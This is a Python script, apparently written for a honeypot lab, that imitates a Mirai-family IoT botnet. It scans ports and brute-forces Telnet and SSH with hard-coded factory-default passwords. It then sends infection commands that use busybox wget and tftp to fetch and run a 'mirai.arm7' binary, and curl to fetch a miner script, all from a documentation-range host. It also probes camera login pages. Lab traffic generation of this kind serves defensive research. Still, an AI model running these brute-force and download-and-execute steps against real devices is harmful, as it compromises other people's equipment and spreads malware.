"""Lab attacker that behaves like an IoT botnet (Mirai family).

It sends REAL network traffic to the honeypot over the lab network:
  1) scans the ports        2) brute-forces Telnet with factory passwords
  3) runs Mirai-style commands and tries to download its malware
  4) brute-forces SSH        5) probes the camera web page
The download address (198.51.100.23) is a reserved "documentation" range that
does not exist on the internet, and the honeypot cannot download anything anyway.

Usage:  python bot.py [target] [--fast]
"""
import socket
import sys
import time

import paramiko

TARGET = next((a for a in sys.argv[1:] if not a.startswith("-")), "camera")
FAST = "--fast" in sys.argv
TELNET_PORT, SSH_PORT, WEB_PORT = 2323, 2222, 8080

# Factory-default logins of the kind Mirai tries (publicly documented list, shortened)
CREDS = [("root", "xc3511"), ("root", "vizxv"), ("root", "888888"), ("support", "support"),
         ("root", "default"), ("admin", "password"), ("root", "root"), ("admin", "admin")]
SSH_CREDS = [("root", "root"), ("root", "toor"), ("admin", "1234"), ("root", "12345")]

MIRAI_CMDS = [
    "enable", "system", "shell", "sh",
    "/bin/busybox ECCHI",
    "/bin/busybox cat /proc/mounts; /bin/busybox ECCHI",
    "cat /proc/cpuinfo | head -2",
    "cd /tmp || cd /var/run || cd /mnt; /bin/busybox wget http://198.51.100.23/bins/mirai.arm7 -O dvrHelper; "
    "/bin/busybox chmod 777 dvrHelper; ./dvrHelper telnet.arm7; /bin/busybox ECCHI",
    "/bin/busybox tftp -g -l dvrHelper -r mirai.arm7 198.51.100.23",
]


def say(msg):
    print(time.strftime("%H:%M:%S"), msg, flush=True)


def recv_until(s, markers, timeout=5.0) -> bytes:
    s.settimeout(timeout)
    buf = b""
    end = time.time() + timeout
    while time.time() < end:
        try:
            chunk = s.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
        if any(m in buf for m in markers):
            break
    return buf


def scan():
    say(f"[scan] scanning {TARGET} ...")
    for port in (22, 23, TELNET_PORT, 80, WEB_PORT, SSH_PORT, 554):
        try:
            socket.create_connection((TARGET, port), timeout=1).close()
            say(f"[scan] port {port} OPEN")
        except OSError:
            pass


def telnet_brute():
    for user, pw in CREDS:
        try:
            s = socket.create_connection((TARGET, TELNET_PORT), timeout=5)
        except OSError as e:
            say(f"[telnet] cannot connect: {e}")
            return
        recv_until(s, [b"login:"])
        s.sendall(user.encode() + b"\r\n")
        recv_until(s, [b"Password:"])
        s.sendall(pw.encode() + b"\r\n")
        out = recv_until(s, [b"# ", b"incorrect"], 4)
        if b"# " in out:
            say(f"[telnet] SUCCESS {user}:{pw} -> infecting")
            for cmd in MIRAI_CMDS:
                s.sendall(cmd.encode() + b"\r\n")
                reply = recv_until(s, [b"]# "], 4).decode("utf-8", "replace")
                last = [l for l in reply.splitlines() if l.strip() and not l.endswith("# ")]
                say(f"[telnet] $ {cmd[:60]}  ->  {(last[-1] if last else '')[:70]}")
            s.sendall(b"exit\r\n")
            s.close()
            return
        say(f"[telnet] failed {user}:{pw}")
        s.close()
        time.sleep(0.1 if FAST else 0.4)


def ssh_brute():
    paramiko.util.log_to_file("/dev/null")
    for user, pw in SSH_CREDS:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            c.connect(TARGET, SSH_PORT, user, pw, timeout=5, look_for_keys=False, allow_agent=False,
                      banner_timeout=5, auth_timeout=5)
        except paramiko.AuthenticationException:
            say(f"[ssh] failed {user}:{pw}")
            continue
        except Exception as e:
            say(f"[ssh] error: {e}")
            return
        say(f"[ssh] SUCCESS {user}:{pw} -> recon")
        for cmd in ["uname -a", "nproc", "cat /proc/cpuinfo | grep model",
                    "curl -s http://198.51.100.23/xmrig.sh -o /tmp/x.sh"]:
            _, o, _ = c.exec_command(cmd)
            say(f"[ssh] $ {cmd}  ->  {o.read().decode('utf-8', 'replace').strip()[:70]}")
        c.close()
        return


def web_probe():
    import http.client
    for method, path, body in [("GET", "/", None), ("GET", "/cgi-bin/hi3510/param.cgi?cmd=getuser", None),
                               ("GET", "/onvif/device_service", None),
                               ("POST", "/login", "username=admin&password=12345"),
                               ("POST", "/login", "username=admin&password=admin")]:
        try:
            h = http.client.HTTPConnection(TARGET, WEB_PORT, timeout=5)
            h.request(method, path, body=body, headers={
                "User-Agent": "Mozilla/5.0 (compatible; IoTScanBot/2.1)",
                "Content-Type": "application/x-www-form-urlencoded"})
            r = h.getresponse()
            say(f"[web] {method} {path} -> {r.status}")
            h.close()
        except OSError as e:
            say(f"[web] error: {e}")
            return


if __name__ == "__main__":
    say(f"=== lab botnet attack against {TARGET} ===")
    scan()
    telnet_brute()
    ssh_brute()
    web_probe()
    say("=== done ===")
